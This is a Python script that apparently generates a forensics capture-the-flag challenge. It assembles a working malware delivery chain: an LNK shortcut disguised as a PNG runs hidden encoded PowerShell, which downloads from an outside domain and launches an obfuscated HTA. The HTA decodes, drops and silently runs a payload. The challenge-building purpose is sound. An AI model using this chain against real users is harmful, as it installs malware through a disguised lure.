#!/usr/bin/env python3
"""Generate the forensic evidence bundle for forensics-countdown.

The player is handed ONE malicious file: dist/New_Year_2025.zip.

Chain (modelled on Cyble's "Festive Facade" New-Year lure + ESET Hodur/Korplug):

  New_Year_2025.zip
    └── New_Year_2025.png        really an MS-SHLLINK shortcut (LNK)
          └── arguments: powershell -enc <base64 utf-16le>     [part 1]
                └── PowerShell writes + runs M.hta
                      └── M.hta: hex-obfuscated JavaScript     [part 2]
                            └── hex -> JS -> base64 "certificate"
                                  └── decoded = wct9039.tmp (zip)
                                        ├── winp.exe (PE dropper)
                                        └── id.data             [part 3]
                                              └── winp.exe XOR config  [part 4]
                                              └── winp.exe RC4 blob    [part 5]
"""
import base64
import os
import shutil
import subprocess
import sys
import zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
FLAG_PATH = os.path.join(ROOT, "solution", "flag.txt")
DIST = os.path.join(ROOT, "dist")
WORK = os.path.join(ROOT, ".scratch-gen")

C2 = "203.0.113.77"
XOR_KEY = "123456789"


def flag_parts():
    flag = open(FLAG_PATH).read().strip()
    inner = flag.split("{", 1)[1].split("}", 1)[0]
    return flag, inner.split("_")


# --- RC4 (identical to the payload's) ---
def rc4(data: bytes, key: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = bytearray()
    for b in data:
        i = (i + 1) & 0xFF
        j = (j + S[i]) & 0xFF
        S[i], S[j] = S[j], S[i]
        out.append(b ^ S[(S[i] + S[j]) & 0xFF])
    return bytes(out)


def xor_bytes(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def make_payload(parts):
    """Write payload_data.h, compile winp.exe, return its bytes."""
    parts_list = [p.encode() for p in parts]

    cfg_plain = (
        "########\n"
        "mutex=Global\\WinpMx7f\n"
        "install=nvdrv\n"
        "c2={}:443\n"
        "hwid={}\n".format(C2, parts[3])
    ).encode()

    stage2_plain = (
        "STAGE2\n"
        "mode=beacon\n"
        "victim=%USERPROFILE%\\AppData\\Roaming\\Microsoft\\Web.Facebook.config\n"
        "seek={}\n".format(parts[4])
    ).encode()

    cfg_enc = xor_bytes(cfg_plain, XOR_KEY.encode())
    rc4_key = str(len(stage2_plain)).encode()
    stage2_hex = rc4(stage2_plain, rc4_key).hex().encode()

    hdr = os.path.join(HERE, "payload_data.h")
    with open(hdr, "wb") as f:
        f.write(b"#pragma once\n")
        f.write(b'static const char cfg_key[] = "' + XOR_KEY.encode() + b'";\n')
        f.write(b"static const unsigned char cfg_enc[] = {" +
                b",".join(b"0x%02x" % b for b in cfg_enc) + b"};\n")
        f.write(b'static const char stage2_hex[] = "' + stage2_hex + b'";\n')

    exe = os.path.join(WORK, "winp.exe")
    subprocess.run(
        ["x86_64-w64-mingw32-gcc", "-Os", "-s", "-o", exe,
         os.path.join(HERE, "winp.c")],
        check=True, capture_output=True,
    )
    return open(exe, "rb").read()


def make_container(winp_bytes, parts):
    """wct9039.tmp — zip holding the payload and its id file."""
    buf = os.path.join(WORK, "wct9039.tmp")
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("winp.exe", winp_bytes)
        z.writestr("id.data", parts[2] + "\n")
    return open(buf, "rb").read()


def make_hta(container_bytes, parts):
    cert = base64.b64encode(container_bytes).decode()

    js = (
        'var o = new ActiveXObject("WScript.Shell");\r\n'
        'var f = new ActiveXObject("Scripting.FileSystemObject");\r\n'
        'var u = "http://ny2025-greetings.online/img/happy_new_year.jpg";\r\n'
        'try { o.Run("cmd /c start " + u, 0); } catch (e) {}\r\n'
        'var c = "' + cert + '";\r\n'
        'var d = "C:\\\\Users\\\\Public\\\\Documents\\\\";\r\n'
        'var t = f.CreateTextFile(d + "wct9039.jpg", true);\r\n'
        't.Write(c); t.Close();\r\n'
        'o.Run(\'cmd /c certutil -decode "\' + d + \'wct9039.jpg" "\' + d + \'wct9039.tmp"\', 0, true);\r\n'
        'o.Run(\'cmd /c expand "\' + d + \'wct9039.tmp" -F:winp.exe C:\\\\Users\\\\Public\\\\Videos\', 0, true);\r\n'
        'o.Run(\'cmd /c C:\\\\Users\\\\Public\\\\Videos\\\\winp.exe\', 0, false);\r\n'
        '// build id: ' + parts[1] + '\r\n'
    )
    js_b64 = base64.b64encode(js.encode()).decode()

    hta = (
        '<html>\r\n'
        '<head>\r\n'
        '<title>Happy New Year 2025</title>\r\n'
        '<HTA:APPLICATION ID="hn" APPLICATIONNAME="hn" WINDOWSTATE="minimize" '
        'SHOWINTASKBAR="no" SYSMENU="no" BORDER="none"/>\r\n'
        '<script language="javascript">\r\n'
        'function b64(s){var t="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/",r="",i=0,v;\r\n'
        's=s.replace(/[^A-Za-z0-9+/=]/g,"");\r\n'
        'while(i<s.length){v=[t.indexOf(s.charAt(i++)),t.indexOf(s.charAt(i++)),t.indexOf(s.charAt(i++)),t.indexOf(s.charAt(i++))];\r\n'
        'r+=String.fromCharCode((v[0]<<2)|(v[1]>>4));\r\n'
        'if(v[2]!==t.length)r+=String.fromCharCode(((v[1]&15)<<4)|(v[2]>>2));\r\n'
        'if(v[3]!==t.length)r+=String.fromCharCode(((v[2]&3)<<6)|v[3]);}\r\n'
        'return r;}\r\n'
        'eval(b64("' + js_b64 + '"));\r\n'
        '</script>\r\n'
        '</head>\r\n'
        '<body bgcolor="#0a1024">\r\n'
        '<h1 style="color:#ffd166">Happy New Year 2025!</h1>\r\n'
        '</body>\r\n'
        '</html>\r\n'
    )
    return hta.encode()


def make_ps(hta_bytes, parts):
    b64 = base64.b64encode(hta_bytes).decode()
    ps = (
        "$ErrorActionPreference='SilentlyContinue'\r\n"
        "$u='http://ny2025-greetings.online/img/happy_new_year.jpg'\r\n"
        "try{(New-Object Net.WebClient).DownloadFile($u,(Join-Path $env:TEMP 'happy_new_year.jpg'))}catch{}\r\n"
        "$h='__HTA_B64__'\r\n"
        "$t=Join-Path $env:TEMP 'M.hta'\r\n"
        "[IO.File]::WriteAllBytes($t,[Convert]::FromBase64String($h))\r\n"
        "Start-Process mshta.exe -ArgumentList ('\"'+$t+'\"')\r\n"
        "# campaign: __CAMPAIGN__\r\n"
    )
    ps = ps.replace("__HTA_B64__", b64).replace("__CAMPAIGN__", parts[0])
    return ps.encode("utf-16le")


def make_lnk(ps_utf16, parts):
    sys.path.insert(0, HERE)
    import make_lnk as L

    enc = base64.b64encode(ps_utf16).decode()
    args = "-nop -w hidden -enc " + enc
    return L.build_lnk(
        target_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        arguments=args,
        working_dir=r"C:\Users\Public",
        relative_path=r"..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        icon_location=r"%SystemRoot%\System32\imageres.dll,-101",
    )


def main():
    flag, parts = flag_parts()
    if len(parts) != 5:
        sys.exit("flag must have 5 underscore-separated parts")

    shutil.rmtree(WORK, ignore_errors=True)
    os.makedirs(WORK, exist_ok=True)
    os.makedirs(DIST, exist_ok=True)

    winp = make_payload(parts)
    container = make_container(winp, parts)
    hta = make_hta(container, parts)
    ps = make_ps(hta, parts)
    lnk = make_lnk(ps, parts)

    zpath = os.path.join(DIST, "New_Year_2025.zip")
    with zipfile.ZipFile(zpath, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("New_Year_2025.png", lnk)

    print("winp.exe bytes :", len(winp))
    print("container bytes:", len(container))
    print("hta bytes      :", len(hta))
    print("ps bytes       :", len(ps))
    print("lnk bytes      :", len(lnk))
    print("zip bytes      :", os.path.getsize(zpath))

    shutil.rmtree(WORK, ignore_errors=True)


if __name__ == "__main__":
    main()
